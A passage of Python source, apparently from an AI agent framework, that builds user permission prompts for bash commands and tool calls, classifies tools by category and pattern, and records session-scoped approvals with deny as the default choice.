        if review_verdict is not None:
            content += (
                f"**AI review:** `{review_verdict.risk_level.value}` risk, "
                f"`{review_verdict.user_authorization.value}` authorization — "
                f"{review_verdict.rationale}\n"
            )
        elif review_enabled:
            content += "**AI review:** unavailable or inconclusive — manual confirmation required\n"
        labels = tuple(dict.fromkeys(self._segment_session_label(seg) for seg in decision.ask_segments)) or (
            decision.bucket,
        )
        choices = {
            "y": "Allow (once)",
            "a": self._format_scope_label(labels, "session"),
        }
        if offer_project:
            patterns = tuple(dict.fromkeys(self._segment_allow_pattern(seg) for seg in decision.ask_segments))
            choices["p"] = self._format_scope_label(patterns, "project")
        choices["n"] = "Deny"

        answers = await self.broker.request(
            [
                InteractionEvent(
                    title="Bash Permission",
                    content=content,
                    choices=choices,
                    default_choice="n",
                )
            ],
            timeout_seconds=timeout_seconds,
        )
        return answers[0][0] if answers and answers[0] else ""

    def _get_category_and_pattern(self, tool_name: str, context: Any) -> Tuple[str, str]:
        """Get tool category and pattern name for permission checking.

        This method determines how to classify a tool for permission rules.

        Returns:
            Tuple of (category, pattern_name)

        Examples:
            Native:  ("db_tools", "execute_sql")
            MCP:     ("mcp.filesystem", "read_file")
            Skills:  ("skills", "deep-analysis")  # skill_name from args
        """
        mcp_server_name = getattr(context, "_datus_mcp_server_name", None)
        if isinstance(mcp_server_name, str) and mcp_server_name:
            return (f"mcp.{mcp_server_name}", tool_name)
        # 1. Skills: load_skill -> extract skill_name as pattern (check BEFORE registry)
        #    This allows permission rules like "skills.admin-*" to match specific skills
        if tool_name == "load_skill":
            args = self._parse_tool_args(context)
            skill_name = args.get("skill_name", "*")
            return ("skills", skill_name)

        # 2. MCP Tools: format "mcp__{server}__{tool}" -> ("mcp.{server}", "{tool}")
        if tool_name.startswith("mcp__"):
            parts = tool_name.split("__")  # ["mcp", "filesystem", "read_file"]
            if len(parts) >= 3:
                server = parts[1]
                method = "__".join(parts[2:])  # Handle multi-part tool names
                return (f"mcp.{server}", method)

        # 3. Check tool registry (Native Tools registered via register_tools())
        category = self.tool_registry.get(tool_name)
        if category is not None:
            return (category, tool_name)

        # 4. Default: unknown category
        logger.debug(f"Tool '{tool_name}' not in registry, using default category 'tools'")
        return ("tools", tool_name)

    def _parse_tool_args(self, context: Any) -> dict:
        """Parse tool arguments from context.

        Args:
            context: Tool context object with tool_arguments attribute

        Returns:
            Dictionary of tool arguments
        """
        try:
            args_str = getattr(context, "tool_arguments", "{}")
            if isinstance(args_str, str):
                return json.loads(args_str)
            elif isinstance(args_str, dict):
                return args_str
            return {}
        except (json.JSONDecodeError, TypeError) as e:
            logger.debug(f"Failed to parse tool arguments: {e}")
            return {}

    async def _request_user_confirmation(
        self,
        category: str,
        pattern_name: str,
        context: Any,
        tool_name: Optional[str] = None,
    ) -> bool:
        """Request user confirmation via InteractionBroker.

        This method uses the async InteractionBroker pattern to prompt
        the user for permission approval.

        Args:
            category: Tool category (e.g., "skills", "mcp.filesystem")
            pattern_name: Specific tool/skill name
            context: Tool context for additional info
            tool_name: Original tool function name (e.g., "load_skill")

        Returns:
            True if user approved, False otherwise
        """
        # Build permission request content (markdown format)
        args = self._parse_tool_args(context)

        content = f"### Permission Request\n\n**Tool:** `{category}.{pattern_name}`\n"

        # Show tool arguments as a readable key/value block. Long SQL / nested
        # values land in fenced code blocks (never truncated); the TUI pages and
        # opens them in a pager.
        args_md = _format_tool_args_markdown(args)
        if args_md:
            content += args_md + "\n"

        answers = await self.broker.request(
            [
                InteractionEvent(
                    title="Permission",
                    content=content,
                    choices={"y": "Allow (once)", "a": "Always allow (session)", "n": "Deny"},
                    default_choice="n",
                )
            ]
        )
        choice = answers[0][0] if answers and answers[0] else ""

        if choice == "a":
            self.permission_manager.approve_for_session(category, pattern_name)
            if tool_name and tool_name != pattern_name:
                self.permission_manager.approve_for_session(category, tool_name)
            return True
        elif choice == "y":
            return True
        else:
            return False
